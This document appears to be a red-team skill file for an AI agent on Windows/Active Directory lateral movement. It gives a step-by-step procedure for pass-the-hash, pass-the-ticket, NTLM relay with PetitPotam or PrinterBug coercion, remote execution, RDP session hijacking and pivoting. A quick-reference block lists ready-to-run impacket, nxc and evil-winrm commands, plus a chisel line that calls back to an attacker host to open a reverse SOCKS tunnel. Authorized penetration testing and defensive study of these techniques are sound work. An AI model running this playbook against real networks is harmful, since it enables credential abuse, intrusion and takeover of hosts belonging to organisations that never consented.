---
name: lateral-movement
description: "Move laterally: pass-the-hash, tickets, relay, remote exec."
version: 0.1.0
author: SnailSploit / Kai Aizen (original), Hermes Agent (rework)
license: MIT
platforms: [linux, macos]
metadata:
  hermes:
    upstream: https://github.com/SnailSploit/claude-red
    tags: [lateral-movement, pass-the-hash, ntlm-relay, psexec, pivoting]
    related_skills: [active-directory-attacks, netexec, persistence]
---

# Lateral Movement

Turn one set of credentials into access on the next host: alternate authentication material,
relay coercion, remote execution, session hijack, and tunneling. Method detail and exact
syntax in `references/`.

## When to Use

- You hold a hash, ticket or cleartext credential for an account with rights elsewhere.
- You need to reach a host that is not directly routable.
- A relay opportunity exists (signing disabled, coercion primitive available).

Don't use for escalating on a single host (see `windows-privesc`) or for domain-wide
escalation paths (see `active-directory-attacks`).

## Prerequisites

- `impacket` suite, `nxc`, `evil-winrm`, `chisel` or `ligolo-ng` on the attack host.
- Target inventory with signing state (`nxc smb <cidr>`), so relay targets are known.
- A note of which accounts hold local admin where, to avoid blind spraying.

## Procedure

1. Confirm the credential type and where it is valid: hash, ccache/ticket, or cleartext.
   Criterion: credential classified and validated against at least one host.
2. Choose the execution channel by stealth need and signing state: `wmiexec` (quiet, no
   service), `smbexec` (no upload), `psexec` (service, loud), `evil-winrm` (interactive).
   Criterion: channel chosen with a stated reason.
3. Execute with pass-the-hash (`-H`), pass-the-ticket (ccache), or overpass-the-hash when
   Kerberos is required. Criterion: command output from the target.
4. If no credential on the next hop, relay: `responder` + `ntlmrelayx`, coerced via
   PetitPotam or PrinterBug, targeting LDAP(S), SMB, or ADCS HTTP. Criterion: coerced
   authentication captured and relayed to a session.
5. Hijack RDP sessions where interactive access is the goal. Criterion: session logged in.
6. Pivot: `chisel` or `ligolo-ng` for a SOCKS path, then repeat steps 1 through 3 through
   the tunnel. Criterion: a host previously unreachable answers.

## Quick Reference

```
nxc smb <cidr> --gen-relay-list relay.txt
impacket-ntlmrelayx -tf relay.txt -smb2support
impacket-ntlmrelayx -t ldaps://<dc> --escalate-user <u> --delegate-access
impacket-wmiexec <dom>/<u>@<t> -hashes :<nthash>
impacket-psexec <dom>/<u>@<t> -hashes :<nthash>
evil-winrm -i <t> -u <u> -H <nthash>
impacket-getTGT <dom>/<u> -hashes :<nthash> -dc-ip <dc>
export KRB5CCNAME=$PWD/<u>.ccache   # getTGT writes <u>.ccache into the cwd
chisel client <attacker>:8080 R:socks
```

`impacket-getTGT` writes the ccache to the working directory, it does not honour `KRB5CCNAME`
for the output path, so export the variable to that file after it returns.

## Pitfalls

- Relay needs the target service's signing disabled. Check `signing:False` and LDAP signing
  before spending time on coercion.
- `ntlmrelayx` and Responder fight over ports 445 and 80; disable Responder's SMB/HTTP
  listeners (`-d`) or the relay never sees the hash.
- Coercion over EFSRPC (PetitPotam) is patched or disabled on many hosts; PrinterBug and
  DFSCoerce are the fallbacks, and all may fail on hardened builds.
- Pass-the-ticket ccaches expire; `klist` first and re-request rather than debugging a dead ticket.
- `psexec` leaves a service and a binary behind. `wmiexec` leaves WMI process artifacts and
  a `%TEMP%` output file.
- SOCKS through chisel is slow; do enumeration on the far side, not over the tunnel.

## Verification

- `nxc smb <t> -u <u> -H <hash>` reports `(Pwn3d!)` before claiming admin on that host.
- The command output comes back with the target's hostname, not the local host's.
- `klist` shows a valid ticket with the right SPN for Kerberos paths.
- After a relay, `nxc ldap <dc> -u <u> -p <p>` confirms the escalated rights took.

## References

_Read only the references the current step needs, one or two at a time._

| File | Topic |
|---|---|
| `references/01-pass-the-hash.md` | Pass-the-hash |
| `references/02-pass-the-ticket-and-overpass-the-hash.md` | Ticket attacks |
| `references/03-ntlm-relay-attacks.md` | Relay and coercion |
| `references/04-remote-execution-methods.md` | WMI, WinRM, DCOM, PsExec |
| `references/05-rdp-session-hijacking.md` | RDP hijack |
| `references/06-ssh-pivoting-and-tunneling.md` | Tunnels and SOCKS |
| `references/07-detection-defender-view.md` | Detection |
| `references/08-engagement-cheatsheet.md` | Command sheet |
| `references/09-key-references.md` | External reading |
